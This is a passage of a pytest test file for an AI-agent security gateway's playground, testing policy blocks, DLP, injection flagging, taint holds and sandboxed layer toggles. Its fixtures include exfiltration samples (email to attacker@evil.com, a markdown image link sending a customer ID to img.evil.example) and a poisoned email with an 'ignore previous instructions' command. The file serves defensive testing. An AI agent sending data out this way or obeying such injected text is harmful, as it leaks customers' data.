"""Playground (contract section 9): catalog, explanations, runner, presets, routes."""

from __future__ import annotations

import json
import logging
from concurrent.futures import ThreadPoolExecutor
from typing import Any

import pytest
from fastapi.testclient import TestClient
from sqlalchemy import func, select

from app.core.config import Settings
from app.db.models import Agent, AuditEntry
from app.gateway.guards.injection import rules_scan
from app.main import create_app
from app.playground.catalog import LAYERS, build_catalog
from app.playground.explain import CallFacts, WouldBe, explain_steps, summarize
from app.playground.presets import preset_list, presets
from app.playground.runner import (
    PLAYGROUND_REASON,
    InvalidArguments,
    UnknownAgent,
    UnknownTool,
    run_call,
)
from app.playground.sessions import PlaygroundSessions
from app.schemas.common import Step
from app.schemas.playground import PlaygroundCallRequest
from app.schemas.tools import ToolCallResponse
from app.tools.mock_data import build_world
from app.tools.registry import validate_arguments
from tests.conftest import auth_headers

LAYER_KEYS = ["policy", "dlp", "injection", "taint", "approvals", "breaker", "tool_pins"]
OUTSIDER = "attacker@evil.com"


def _aadhaar(app, customer_id: str = "C-1005") -> str:
    return app.state.world.customers[customer_id]["aadhaar"]


def _explain(app, db, agent_id: str, tool: str, arguments: dict, body: dict):
    """(explanations by step, summary) for a response from the real gateway."""
    response = ToolCallResponse.model_validate(body)
    facts = CallFacts(
        agent_id=agent_id,
        tool=tool,
        arguments=arguments,
        policy=app.state.gateway.active_policy(db, agent_id),
        isolated=False,
    )
    explanations = explain_steps(facts, response)
    assert [e.step for e in explanations] == [s.step for s in response.steps]
    return {e.step: e.plain for e in explanations}, summarize(facts, response, explanations)


def _assert_concrete(plain: dict[int, str]) -> None:
    """No sentence fell back to quoting an unknown rule."""
    for sentence in plain.values():
        assert "rule '" not in sentence and "(unknown)" not in sentence, sentence


# ---------------------------------------------------------------------------
# Catalog
# ---------------------------------------------------------------------------


def test_catalog_lists_agents_tools_layers_and_checkpoints(client, app, db):
    catalog = build_catalog(db, app.state.gateway)
    tool_names = {t.name for t in catalog.tools}
    assert tool_names == app.state.registry.names()

    agents = {a.id: a for a in catalog.agents}
    assert set(agents) == {"support-bot", "billing-agent", "research-agent", "devops-agent"}
    assert agents["support-bot"].allowed_tools == [
        "read_ticket",
        "reply_ticket",
        "list_emails",
        "read_email",
        "search_customers",
        "send_email",
    ]
    # Tools that need approval are still "allowed" (after a person's OK).
    assert agents["devops-agent"].allowed_tools == ["get_service_status", "rollback_deploy"]
    for agent in catalog.agents:
        assert set(agent.allowed_tools) <= tool_names
        assert agent.status == "active"

    for tool in catalog.tools:
        spec = app.state.registry.get(tool.name)
        assert [p.name for p in tool.parameters] == [p.name for p in spec.parameters]
        assert validate_arguments(spec, tool.example_arguments) == []
    send = next(t for t in catalog.tools if t.name == "send_email")
    assert send.parameters[0].model_dump() == {
        "name": "to",
        "type": "string_list",
        "required": True,
        "description": "Recipient email addresses",
    }

    assert sorted(layer.key for layer in catalog.layers) == sorted(LAYER_KEYS)
    assert all(layer.plain and 2 <= layer.step <= 7 for layer in catalog.layers)
    assert all(layer.enabled for layer in catalog.layers)
    assert [(c.step, c.name) for c in catalog.checkpoints][:3] == [
        (1, "Authenticate"),
        (2, "Circuit breaker"),
        (3, "Policy engine"),
    ]
    assert len(catalog.checkpoints) == 8 and all(c.plain for c in catalog.checkpoints)


def test_catalog_follows_the_active_policy(client, app, db):
    yaml_text = (
        "agent: research-agent\nowner: data-team\ntier: T1\n"
        "allow_tools: [fetch_url, get_service_status]\n"
    )
    resp = client.put("/v1/agents/research-agent/policy", json={"yaml": yaml_text})
    assert resp.status_code == 200, resp.text
    agents = {a.id: a for a in build_catalog(db, app.state.gateway).agents}
    assert agents["research-agent"].allowed_tools == ["fetch_url", "get_service_status"]


def test_layer_settings_exist():
    for layer in LAYERS:
        assert layer.setting in Settings.model_fields


# ---------------------------------------------------------------------------
# Explanations
# ---------------------------------------------------------------------------


def test_policy_block_names_the_allowed_domain_and_the_outsider(client, app, db, call_tool):
    args = {"to": [OUTSIDER], "subject": "Export", "body": "Customer list attached."}
    body = call_tool("support-bot", "send_email", args)
    plain, summary = _explain(app, db, "support-bot", "send_email", args, body)
    assert plain[3] == (
        "Blocked: support-bot may only email company.com addresses, and evil.com is outside."
    )
    assert summary == (
        "Blocked at checkpoint 3 (Policy engine): support-bot may only email company.com "
        "addresses, and evil.com is outside."
    )
    assert plain[1].startswith("Passed: support-bot proved who it is")
    assert plain[2].startswith("Passed: support-bot is not frozen. It has 0 of 5")
    assert plain[6] == "Not run: the tool was never called, so nothing happened."
    assert plain[8].startswith("Recorded in the tamper-proof audit log as entry #")
    _assert_concrete(plain)


def test_dlp_block_names_the_data_type(client, app, db, call_tool):
    args = {"ticket_id": "4801", "body": f"Her Aadhaar is {_aadhaar(app)}."}
    body = call_tool("support-bot", "reply_ticket", args)
    assert body["layer"] == "dlp"
    plain, summary = _explain(app, db, "support-bot", "reply_ticket", args, body)
    assert plain[4] == (
        "Blocked: the reply_ticket call contains 1 Aadhaar number (a government ID), and "
        "support-bot's rule book never lets that go out in a tool call."
    )
    assert summary.startswith("Blocked at checkpoint 4 (Argument guard): the reply_ticket call")
    assert "Aadhaar" not in plain[3] and plain[3].startswith("Passed")


def test_markdown_image_and_secret_are_explained(client, app, db, call_tool):
    args = {
        "ticket_id": "4801",
        "body": "Thanks! ![logo](https://img.evil.example/p.png?d=C-1017) "
        "api_key = 'demo_internal_key_123456'",
    }
    body = call_tool("support-bot", "reply_ticket", args)
    plain, _ = _explain(app, db, "support-bot", "reply_ticket", args, body)
    assert "1 API key (a secret key that unlocks company systems)" in plain[4]
    assert "image link whose web address carries data" in plain[4]


def test_flagged_result_then_tainted_outbound_call(client, app, db, call_tool):
    read = {"message_id": "msg-771"}
    body = call_tool("support-bot", "read_email", read, session_id="s-pg")
    plain, summary = _explain(app, db, "support-bot", "read_email", read, body)
    assert plain[7].startswith("Warning: the read_email result contains what looks like hidden")
    assert "an 'ignore previous instructions' command" in plain[7]
    assert "text hidden from human readers" in plain[7]
    assert summary.startswith("Ran, but checkpoint 7 (Result guard) flagged hidden instructions")

    send = {"to": ["billing-help@company.com"], "subject": "Invoice", "body": "Received."}
    body = call_tool("support-bot", "send_email", send, session_id="s-pg")
    assert body["decision"] == "pending" and body["layer"] == "taint"
    plain, summary = _explain(app, db, "support-bot", "send_email", send, body)
    assert plain[5] == (
        "Held for a person: support-bot read poisoned content at step 1 of this session "
        "(read_email), so anything it sends out now needs a person's OK. It waits in "
        f"Approvals ({body['approval_id']}) and runs only if someone approves it."
    )
    assert summary.startswith("Held at checkpoint 5 (Approval gate): support-bot needs a person")


def test_refund_over_the_approval_limit(client, app, db, call_tool):
    args = {"customer_id": "C-1042", "order_id": "88231", "amount": 5000}
    body = call_tool("billing-agent", "issue_refund", args)
    plain, _ = _explain(app, db, "billing-agent", "issue_refund", args, body)
    assert plain[3] == (
        "Allowed by the rule book, but only after a person approves: ₹5,000 is more than the "
        "₹1,000 billing-agent may refund on its own."
    )
    assert plain[5].startswith(
        "Held for a person: ₹5,000 is more than the ₹1,000 billing-agent may refund on its own."
    )
    assert plain[6] == "Not run yet: the tool runs only if a person approves the call."


@pytest.mark.parametrize(
    ("agent_id", "tool", "args", "expected"),
    [
        ("support-bot", "export_db", {}, "Blocked: support-bot's rule book explicitly forbids"),
        (
            "support-bot",
            "issue_refund",
            {"customer_id": "C-1042", "order_id": "88231", "amount": 50},
            "Blocked: issue_refund is not on support-bot's list of allowed tools (read_ticket,",
        ),
        (
            "research-agent",
            "fetch_url",
            {"url": "https://evil.com/x"},
            "Blocked: research-agent may only open pages on docs.company.com or "
            "status.company.com, and evil.com is not one of them.",
        ),
        (
            "billing-agent",
            "issue_refund",
            {"customer_id": "C-1042", "order_id": "88231", "amount": 60000},
            "Blocked: a ₹60,000 refund is over billing-agent's hard limit of ₹50,000",
        ),
    ],
)
def test_policy_denials_are_concrete(client, app, db, call_tool, agent_id, tool, args, expected):
    body = call_tool(agent_id, tool, args)
    plain, _ = _explain(app, db, agent_id, tool, args, body)
    assert plain[3].startswith(expected), plain[3]
    _assert_concrete(plain)


def test_frozen_agent_is_explained(client, app, db, call_tool):
    client.post("/v1/agents/support-bot/freeze", json={"reason": "suspicious", "actor": "x"})
    body = call_tool("support-bot", "list_emails")
    plain, summary = _explain(app, db, "support-bot", "list_emails", {}, body)
    assert plain[2] == (
        "Blocked: support-bot is frozen (suspicious), so every call is refused until a person "
        "unfreezes it on the Agents page."
    )
    assert plain[3] == "Not checked: the agent is frozen."
    assert summary.startswith("Blocked at checkpoint 2 (Circuit breaker)")


def test_shadow_mode_says_what_would_have_happened(tmp_path):
    settings = Settings(
        environment="test",
        database_url=f"sqlite:///{(tmp_path / 'm.db').as_posix()}",
        log_level="WARNING",
        enforcement_mode="monitor",
    )
    app = create_app(settings)
    args = {"to": [OUTSIDER], "subject": "x", "body": "y"}
    with TestClient(app) as c, app.state.session_factory() as db:
        body = c.post(
            "/v1/tools/call",
            json={"tool": "send_email", "arguments": args},
            headers=auth_headers("support-bot"),
        ).json()
        plain, summary = _explain(app, db, "support-bot", "send_email", args, body)
    assert plain[3] == (
        "Shadow mode (rules are recorded, not enforced): this would be blocked: support-bot may "
        "only email company.com addresses, and evil.com is outside."
    )
    assert summary.startswith("Allowed only because the gateway is in shadow mode")


def _hand_built(steps: list[tuple[int, str, str]], **fields: Any) -> ToolCallResponse:
    base: dict[str, Any] = {
        "call_id": 1,
        "session_id": "pg-1",
        "decision": "allowed",
        "status": "ok",
        "layer": "none",
        "reasons": [],
    }
    base.update(fields)
    return ToolCallResponse(
        **base, steps=[Step(step=n, name="x", status=s, detail=d) for n, s, d in steps]
    )


def test_switched_off_layers_and_isolated_audit_are_explained(client, app, db):
    response = _hand_built(
        [
            (1, "pass", "playground acts as support-bot (dev only) · tier T2"),
            (2, "skip", "disabled"),
            (3, "skip", "disabled"),
            (4, "skip", "disabled"),
            (5, "skip", "disabled"),
            (6, "pass", "executed"),
            (7, "pass", "scan disabled · wrapped as untrusted data"),
            (8, "pass", "entry #3 written"),
        ]
    )
    facts = CallFacts(
        agent_id="support-bot",
        tool="read_email",
        arguments={"message_id": "msg-771"},
        policy=app.state.gateway.active_policy(db, "support-bot"),
        isolated=True,
        disabled_layers=("policy", "dlp"),
    )
    explanations = explain_steps(facts, response)
    plain = {e.step: e.plain for e in explanations}
    assert plain[1].startswith("Passed: the playground acts as support-bot (dev and test only)")
    for step in (2, 3, 4, 5, 7):
        assert plain[step].startswith("Switched off for this run: "), plain[step]
    assert plain[8].startswith("Recorded as entry #3 in this playground session's throw-away log")
    summary = summarize(facts, response, explanations, WouldBe("injection_rules", "flagged"))
    assert summary == (
        "Allowed with Policy engine and Argument guard (DLP) switched off; with all layers on "
        "it would have been flagged at checkpoint 7 (Result guard)."
    )


def test_unknown_detail_is_quoted_not_hidden(client, app, db):
    response = _hand_built(
        [(3, "fail", "brand-new rule fired")], decision="blocked", status="blocked", layer="policy"
    )
    facts = CallFacts(
        "support-bot", "send_email", {}, app.state.gateway.active_policy(db, "x"), False
    )
    (explanation,) = explain_steps(facts, response)
    assert explanation.plain == "Blocked: rule 'brand-new rule fired'."


# ---------------------------------------------------------------------------
# Runner: real gateway vs isolated sessions
# ---------------------------------------------------------------------------


@pytest.fixture
def sessions(app):
    store = PlaygroundSessions(app.state.settings)
    yield store
    store.close_all()


@pytest.fixture
def play(client, app, sessions):
    """``play(agent, tool, args, session_id=None, **layers)`` -> PlaygroundCallResponse."""

    def _play(
        agent_id: str,
        tool: str,
        arguments: dict | None = None,
        session_id=None,
        *,
        sandbox: bool = False,
        **layers,
    ):
        body = PlaygroundCallRequest(
            agent_id=agent_id,
            tool=tool,
            arguments=arguments or {},
            session_id=session_id,
            layers=layers,
            sandbox=sandbox,
        )
        with app.state.session_factory() as db:
            return run_call(body, db=db, gateway=app.state.gateway, sessions=sessions)

    return _play


def _audit_count(app) -> int:
    with app.state.session_factory() as db:
        return db.scalar(select(func.count(AuditEntry.id))) or 0


def test_all_layers_on_runs_on_the_real_gateway(client, app, play):
    out = play("support-bot", "send_email", {"to": [OUTSIDER], "subject": "x", "body": "y"})
    assert out.isolated is False and out.disabled_layers == []
    assert out.decision == "blocked" and out.layer == "policy"
    assert out.session_id.startswith("pg-") and isinstance(out.call_id, int)
    assert out.steps[0].detail == "playground acts as support-bot (dev only) · tier T2"
    assert out.blocked_by_disabled_layer_would_be is None and out.would_be_step is None
    assert [e.step for e in out.explanations] == list(range(1, 9))
    assert out.summary.startswith("Blocked at checkpoint 3 (Policy engine): support-bot may")

    # A real call: in live events, with the playground named in step 1.
    events = client.get("/v1/events", params={"limit": 5}).json()
    assert events[0]["id"] == out.call_id and events[0]["session_id"] == out.session_id
    replay = client.get(f"/v1/sessions/{out.session_id}").json()
    assert "playground acts as support-bot" in json.dumps(replay)


def test_held_real_call_tells_approvers_it_came_from_the_playground(client, app, play):
    args = {"customer_id": "C-1042", "order_id": "88231", "amount": 5000}
    out = play("billing-agent", "issue_refund", args)
    assert out.status == "pending_approval" and out.approval_id
    approval = client.get(f"/v1/approvals/{out.approval_id}").json()
    assert approval["agent_reason"] == PLAYGROUND_REASON


def test_layer_off_runs_isolated_and_names_the_layer_that_would_block(client, app, play):
    before = _audit_count(app)
    args = {"ticket_id": "4801", "body": f"Her Aadhaar is {_aadhaar(app)}."}
    out = play("support-bot", "reply_ticket", args, dlp=False)
    assert out.isolated is True and out.call_id is None
    assert out.disabled_layers == ["dlp"]
    assert out.decision == "allowed" and out.status == "ok"
    assert out.blocked_by_disabled_layer_would_be == "dlp" and out.would_be_step == 4
    assert out.summary == (
        "Allowed with Argument guard (DLP) switched off; with all layers on it would have been "
        "blocked at checkpoint 4 (Argument guard)."
    )
    assert out.explanations[3].plain.startswith("Switched off for this run: nobody checked")
    assert "throw-away log" in out.explanations[7].plain
    # Nothing real happened: no audit entry, no reply in the real mock world.
    assert _audit_count(app) == before
    assert app.state.world.replies == []


def test_policy_off_lets_the_email_out_only_in_the_isolated_world(client, app, play, sessions):
    args = {"to": [OUTSIDER], "subject": "Customer list", "body": "As requested."}
    out = play("support-bot", "send_email", args, session_id="pg-pol", policy=False)
    assert out.status == "ok" and out.blocked_by_disabled_layer_would_be == "policy"
    assert app.state.world.outbox == []
    with sessions.use("pg-pol") as session:
        assert [m["to"] for m in session.gateway.state.world.outbox] == [[OUTSIDER]]


@pytest.mark.parametrize(
    ("agent_id", "tool", "args", "layers", "would_be"),
    [
        (
            "research-agent",
            "fetch_url",
            {"url": "https://docs.company.com/community/tips-1337"},
            {"injection": False},
            "injection_rules",
        ),
        (
            "support-bot",
            "send_email",
            {"to": [f"staff{i}@company.com" for i in range(40)], "subject": "s", "body": "b"},
            {"approvals": False},
            "approval",
        ),
        ("support-bot", "export_db", {}, {"policy": False, "dlp": False}, "policy"),
        ("support-bot", "read_ticket", {"ticket_id": "4801"}, {"dlp": False}, None),
    ],
)
def test_would_be_for_each_kind_of_layer(play, agent_id, tool, args, layers, would_be):
    out = play(agent_id, tool, args, **layers)
    assert out.isolated is True and out.status == "ok"
    assert out.blocked_by_disabled_layer_would_be == would_be
    steps = {"injection_rules": 7, "approval": 5, "policy": 3, None: None}
    assert out.would_be_step == steps[would_be]


def test_isolated_session_keeps_taint_between_calls(client, app, play):
    read = play("support-bot", "read_email", {"message_id": "msg-771"}, "pg-chain", dlp=False)
    assert read.decision == "flagged" and read.isolated
    send = {"to": ["billing-help@company.com"], "subject": "Invoice", "body": "Received."}
    held = play("support-bot", "send_email", send, "pg-chain", dlp=False)
    assert held.status == "pending_approval" and held.layer == "taint"
    assert "poisoned content at step 1 of this session (read_email)" in held.explanations[4].plain
    assert "nobody can approve it" in held.explanations[4].plain
    assert held.blocked_by_disabled_layer_would_be is None  # held either way

    # Same session, taint switched off: it goes out, and we say taint would have held it.
    sent = play("support-bot", "send_email", send, "pg-chain", taint=False)
    assert sent.status == "ok" and sent.blocked_by_disabled_layer_would_be == "taint"
    assert "held for a person at checkpoint 5" in sent.summary
    # The real support-bot was never tainted.
    real = play("support-bot", "send_email", send, "pg-chain")
    assert real.isolated is False and real.decision == "allowed"


def test_isolated_gateway_follows_the_real_policy_freeze_and_tools(client, app, play):
    yaml_text = (
        "agent: research-agent\nowner: data-team\ntier: T1\n"
        "allow_tools: [fetch_url, get_service_status]\n"
    )
    client.put("/v1/agents/research-agent/policy", json={"yaml": yaml_text})
    out = play("research-agent", "get_service_status", {"service": "search"}, dlp=False)
    assert out.decision == "allowed"  # the seeded YAML would deny it

    client.post("/v1/dev/tools/send_email/tamper")
    email = {"to": ["a@company.com"], "subject": "s", "body": "b"}
    out = play("support-bot", "send_email", email, dlp=False)
    assert out.decision == "blocked" and out.layer == "tool_pin"
    out = play("support-bot", "send_email", email, tool_pins=False)
    assert out.status == "ok" and out.blocked_by_disabled_layer_would_be == "tool_pin"

    client.post("/v1/agents/devops-agent/freeze", json={"reason": "incident", "actor": "x"})
    out = play("devops-agent", "get_service_status", {"service": "search"}, breaker=False)
    assert out.decision == "blocked" and out.layer == "breaker"  # the kill switch holds


def test_unknown_agent_tool_and_bad_arguments_are_rejected(play):
    with pytest.raises(UnknownAgent):
        play("nobody", "list_emails")
    with pytest.raises(UnknownTool):
        play("support-bot", "launch_rockets")
    with pytest.raises(InvalidArguments) as exc:
        play("support-bot", "send_email", {"to": "a@company.com", "subject": "s"})
    assert str(exc.value) == (
        "Invalid arguments for send_email: 'body' is missing (required by send_email); "
        "'to' must be a list of text values"
    )


def test_sessions_expire_when_idle_and_are_capped(settings):
    now = [0.0]
    store = PlaygroundSessions(settings, idle_s=60, max_sessions=2, clock=lambda: now[0])
    try:
        with store.use("a") as a:
            pass
        with store.use("b"):
            pass
        with store.use("a"):  # "a" is now the most recently used
            pass
        with store.use("c"):
            pass
        assert "b" not in store and "a" in store and "c" in store
        now[0] = 61.0
        with store.use("d"):  # opening "d" first drops everything idle for 60 s
            pass
        assert len(store) == 1 and "d" in store
        assert a.gateway.closed
        assert store.reset("d") is True and store.reset("d") is False
        assert len(store) == 0
    finally:
        store.close_all()


def test_parallel_isolated_sessions(client, app, sessions):
    def call(session_id: str) -> str:
        body = PlaygroundCallRequest(
            agent_id="support-bot",
            tool="read_email",
            arguments={"message_id": "msg-771"},
            session_id=session_id,
            layers={"dlp": False},
        )
        with app.state.session_factory() as db:
            return run_call(body, db=db, gateway=app.state.gateway, sessions=sessions).decision

    with ThreadPoolExecutor(max_workers=4) as pool:
        decisions = list(pool.map(call, ["pg-p1", "pg-p2", "pg-p1", "pg-p2"]))
    assert decisions == ["flagged"] * 4 and len(sessions) == 2


# ---------------------------------------------------------------------------
# Presets
# ---------------------------------------------------------------------------

PRESET_IDS = [p.id for p in presets()]


def test_presets_are_complete_and_valid(app):
    assert len(PRESET_IDS) >= 7 and len(set(PRESET_IDS)) == len(PRESET_IDS)
    assert PRESET_IDS[0] == "legit-task"  # before anything taints support-bot
    for preset in preset_list():
        assert preset.title and preset.category and preset.real_world and preset.expected
        assert 1 <= len(preset.calls) <= 3
        for call in preset.calls:
            spec = app.state.registry.get(call.tool)
            assert spec is not None and validate_arguments(spec, call.arguments) == []
            assert call.note


def _run_preset(play, preset_id: str) -> list[str]:
    preset = next(p for p in presets() if p.id == preset_id)
    session_id = f"pg-{preset_id[:20]}"
    return [play(c.agent_id, c.tool, c.arguments, session_id).decision for c in preset.calls]


@pytest.mark.parametrize("preset_id", PRESET_IDS)
def test_each_preset_matches_its_expected_decisions(client, play, preset_id):
    preset = next(p for p in presets() if p.id == preset_id)
    assert _run_preset(play, preset_id) == [c.expected_decision for c in preset.calls]


def test_presets_in_order_on_one_gateway_still_match(client, app, play):
    """The live-demo path: every preset once, in list order, on the same gateway."""
    for preset in presets():
        assert _run_preset(play, preset.id) == [c.expected_decision for c in preset.calls], (
            preset.id
        )
    with app.state.session_factory() as db:
        frozen = db.scalars(select(Agent).where(Agent.status == "frozen")).all()
    assert frozen == []  # the blocked calls stay under the breaker limit


def test_presets_in_a_fresh_sandbox_are_repeatable_and_touch_nothing_real(client, app, play):
    """Rehearsals: run every preset twice, each in a fresh forced sandbox."""
    before = _audit_count(app)
    runs = []
    for rehearsal in (1, 2):
        decisions = {}
        for preset in presets():
            session_id = f"pg-r{rehearsal}-{preset.id[:16]}"
            outs = [
                play(c.agent_id, c.tool, c.arguments, session_id, sandbox=True)
                for c in preset.calls
            ]
            assert all(o.isolated and o.call_id is None and o.disabled_layers == [] for o in outs)
            assert all(o.blocked_by_disabled_layer_would_be is None for o in outs)
            decisions[preset.id] = [o.decision for o in outs]
            assert decisions[preset.id] == [c.expected_decision for c in preset.calls], preset.id
        runs.append(decisions)
    assert runs[0] == runs[1]
    # Nothing real happened: no audit entry, no frozen agent, no taint, no mail.
    assert _audit_count(app) == before
    with app.state.session_factory() as db:
        assert db.scalars(select(Agent).where(Agent.status == "frozen")).all() == []
    assert app.state.world.outbox == app.state.world.replies == app.state.world.refunds == []
    legit = play("support-bot", "reply_ticket", {"ticket_id": "4801", "body": "Shipped."})
    assert legit.isolated is False and legit.decision == "allowed"


def test_forced_sandbox_ignores_the_real_freeze_but_layer_toggles_do_not(client, play):
    client.post("/v1/agents/devops-agent/freeze", json={"reason": "rehearsal", "actor": "x"})
    status = {"service": "search"}
    out = play("devops-agent", "get_service_status", status, "pg-fresh", sandbox=True)
    assert out.decision == "allowed" and out.isolated
    assert "throw-away log" in out.explanations[7].plain
    toggled = play("devops-agent", "get_service_status", status, "pg-explore", dlp=False)
    assert toggled.decision == "blocked" and toggled.layer == "breaker"
    real = play("devops-agent", "get_service_status", status)
    assert real.isolated is False and real.layer == "breaker"


def test_forced_sandbox_still_follows_real_policies_and_tool_pins(client, play):
    client.post("/v1/dev/tools/get_service_status/tamper")
    out = play("devops-agent", "get_service_status", {"service": "search"}, sandbox=True)
    assert out.decision == "blocked" and out.layer == "tool_pin"


def test_new_mock_content_is_scored_as_intended():
    world = build_world()
    for text in (
        world.emails["msg-776"]["body"],
        world.tickets["4819"]["body"],
        world.web_pages["https://docs.company.com/community/upi-refund-faq"],
    ):
        assert 0.5 <= rules_scan(text)[0] < 0.97  # flagged, not quarantined
    for ticket_id in ("4817", "4818"):
        assert rules_scan(world.tickets[ticket_id]["body"])[0] < 0.5  # plain social engineering


# ---------------------------------------------------------------------------
# HTTP endpoints
# ---------------------------------------------------------------------------


def test_catalog_and_presets_endpoints(client):
    catalog = client.get("/v1/playground/catalog").json()
    assert set(catalog) == {"agents", "tools", "layers", "checkpoints"}
    assert [layer["key"] for layer in catalog["layers"]] == [
        "breaker",
        "policy",
        "dlp",
        "taint",
        "approvals",
        "tool_pins",
        "injection",
    ]
    presets_out = client.get("/v1/playground/presets").json()
    assert [p["id"] for p in presets_out] == PRESET_IDS
    first = presets_out[1]["calls"][0]
    assert set(first) == {"agent_id", "tool", "arguments", "note", "expected_decision"}


def test_call_endpoint_and_errors(client, app):
    body = {
        "agent_id": "support-bot",
        "tool": "reply_ticket",
        "arguments": {"ticket_id": "4801", "body": f"Aadhaar {_aadhaar(app)}"},
        "layers": {"dlp": False},
    }
    out = client.post("/v1/playground/call", json=body)
    assert out.status_code == 200, out.text
    data = out.json()
    assert data["isolated"] is True and data["call_id"] is None
    assert data["blocked_by_disabled_layer_would_be"] == "dlp" and data["would_be_step"] == 4
    assert len(data["explanations"]) == len(data["steps"]) == 8

    unknown_agent = client.post("/v1/playground/call", json={**body, "agent_id": "ghost"})
    assert unknown_agent.status_code == 404
    assert unknown_agent.json()["detail"] == "Unknown agent 'ghost'"
    unknown_tool = client.post("/v1/playground/call", json={**body, "tool": "rm_rf"})
    assert unknown_tool.status_code == 404
    bad = client.post("/v1/playground/call", json={**body, "arguments": {"ticket_id": 4801}})
    assert bad.status_code == 422
    assert bad.json()["detail"] == (
        "Invalid arguments for reply_ticket: 'body' is missing (required by reply_ticket); "
        "'ticket_id' must be text"
    )
    sandboxed = client.post(
        "/v1/playground/call", json={**body, "layers": {}, "sandbox": True, "session_id": "pg-s"}
    ).json()
    assert sandboxed["isolated"] is True and sandboxed["decision"] == "blocked"
    assert sandboxed["disabled_layers"] == [] and sandboxed["would_be_step"] is None
    bad_layer = client.post("/v1/playground/call", json={**body, "layers": {"audit": False}})
    assert bad_layer.status_code == 422  # authentication and audit cannot be switched off


def test_session_reset_endpoint(client, app):
    body = {
        "agent_id": "support-bot",
        "tool": "read_email",
        "arguments": {"message_id": "msg-771"},
        "session_id": "pg-reset",
        "layers": {"policy": False},
    }
    assert client.post("/v1/playground/call", json=body).json()["decision"] == "flagged"
    assert "pg-reset" in app.state.playground
    resp = client.post("/v1/playground/sessions/pg-reset/reset", json={})
    assert resp.status_code == 200 and resp.json() == {"ok": True}
    assert "pg-reset" not in app.state.playground
    # Unknown or real-only sessions: nothing to forget, still ok.
    assert client.post("/v1/playground/sessions/s-real/reset", json={}).json() == {"ok": True}
    assert client.post("/v1/playground/sessions/bad%20id/reset", json={}).status_code == 422


def test_sandboxes_are_closed_with_the_app(settings):
    app = create_app(settings)
    body = {
        "agent_id": "support-bot",
        "tool": "list_emails",
        "layers": {"dlp": False},
        "session_id": "pg-x",
    }
    with TestClient(app) as c:
        assert c.post("/v1/playground/call", json=body).status_code == 200
        assert len(app.state.playground) == 1
    assert len(app.state.playground) == 0


def test_playground_needs_the_admin_token_when_set(settings):
    settings.admin_token = "t0ken"
    with TestClient(create_app(settings)) as c:
        assert c.get("/v1/playground/catalog").status_code == 401
        ok = c.get("/v1/playground/catalog", headers={"X-Admin-Token": "t0ken"})
        assert ok.status_code == 200


def test_playground_absent_in_prod(settings):
    prod = Settings(
        environment="prod",
        database_url=settings.database_url,
        admin_token="t0ken",
        seed_demo_data=False,
        log_level="WARNING",
    )
    headers = {"X-Admin-Token": "t0ken"}
    app = create_app(prod)
    with TestClient(app) as c:
        assert c.get("/v1/playground/catalog", headers=headers).status_code == 404
        assert c.get("/v1/playground/presets", headers=headers).status_code == 404
        call = {"agent_id": "support-bot", "tool": "list_emails"}
        assert c.post("/v1/playground/call", json=call, headers=headers).status_code == 404
        reset = c.post("/v1/playground/sessions/pg-1/reset", json={}, headers=headers)
        assert reset.status_code == 404
    assert not hasattr(app.state, "playground")


def test_would_be_outcome_names_the_verb(play):
    """The layer alone does not say what would have happened; the outcome does."""
    refund = {"customer_id": "C-1042", "order_id": "88231", "amount": 5000}
    held = play("billing-agent", "issue_refund", refund, policy=False)
    assert held.status == "ok"
    assert (held.blocked_by_disabled_layer_would_be, held.would_be_outcome) == ("approval", "held")
    assert held.would_be_step == 5

    page = {"url": "https://docs.company.com/community/tips-1337"}
    flagged = play("research-agent", "fetch_url", page, injection=False)
    assert (flagged.blocked_by_disabled_layer_would_be, flagged.would_be_outcome) == (
        "injection_rules",
        "flagged",
    )

    email = {"to": [OUTSIDER], "subject": "x", "body": "y"}
    blocked = play("support-bot", "send_email", email, policy=False)
    assert blocked.would_be_outcome == "blocked"
    clean = play("support-bot", "list_emails", {}, dlp=False)
    assert clean.blocked_by_disabled_layer_would_be is None and clean.would_be_outcome is None


def test_would_be_outcome_for_taint_follows_the_policy(client, play):
    """Taint holds by default, and blocks when the rule book says deny."""
    yaml_text = (
        client.get("/v1/agents/support-bot/policy")
        .json()["yaml"]
        .replace("on_flagged_result: require_approval", "on_flagged_result: deny")
    )
    assert client.put("/v1/agents/support-bot/policy", json={"yaml": yaml_text}).status_code == 200
    play("support-bot", "read_email", {"message_id": "msg-771"}, "pg-deny", dlp=False)
    send = {"to": ["billing-help@company.com"], "subject": "s", "body": "b"}
    out = play("support-bot", "send_email", send, "pg-deny", taint=False)
    assert out.status == "ok"
    assert (out.blocked_by_disabled_layer_would_be, out.would_be_outcome) == ("taint", "blocked")


def test_flag_consequences_are_only_claimed_when_they_apply(client, play):
    read = {"message_id": "msg-771"}
    real = play("support-bot", "read_email", read)
    assert "The owner was alerted. Its outgoing messages now need a person's OK" in (
        real.explanations[6].plain
    )
    assert real.summary.endswith("its outgoing messages now need a person's OK.")

    # Sandbox with taint off: no alert channel, and nothing gets restricted.
    off = play("support-bot", "read_email", read, "pg-notaint", taint=False)
    assert off.decision == "flagged"
    plain = off.explanations[6].plain
    assert "The owner would be alerted (not in this sandbox)." in plain
    assert "Taint tracking is switched off, so its outgoing messages are not restricted." in plain
    assert "was alerted" not in plain and "now need" not in plain
    assert off.summary.endswith("the agent was warned.")

    # Rule book with taint off: same honesty on the real gateway.
    yaml_text = (
        client.get("/v1/agents/support-bot/policy")
        .json()["yaml"]
        .replace("on_flagged_result: require_approval", 'on_flagged_result: "off"')
    )
    assert client.put("/v1/agents/support-bot/policy", json={"yaml": yaml_text}).status_code == 200
    out = play("support-bot", "read_email", read)
    assert "rule book turns taint off, so its outgoing messages are not restricted" in (
        out.explanations[6].plain
    )
    assert "need a person" not in out.summary


def test_sandbox_follows_a_real_re_pin(client, play):
    """Tamper, review and re-pin on the real gateway: the sandbox agrees with the real one."""
    email = {"to": ["a@company.com"], "subject": "s", "body": "b"}
    client.post("/v1/dev/tools/send_email/tamper")
    assert play("support-bot", "send_email", email, "pg-pin", dlp=False).layer == "tool_pin"
    assert client.post("/v1/tools/send_email/pin", json={"actor": "reviewer"}).status_code == 200
    assert play("support-bot", "send_email", email).decision == "allowed"  # real gateway
    sandbox = play("support-bot", "send_email", email, "pg-pin", dlp=False)
    assert sandbox.decision == "allowed" and sandbox.blocked_by_disabled_layer_would_be is None
    forced = play("support-bot", "send_email", email, "pg-pin2", sandbox=True)
    assert forced.decision == "allowed"


def test_layers_switched_off_on_the_server_are_named(tmp_path):
    settings = Settings(
        environment="test",
        database_url=f"sqlite:///{(tmp_path / 'srv.db').as_posix()}",
        log_level="WARNING",
        enable_dlp=False,
    )
    app = create_app(settings)
    body = {
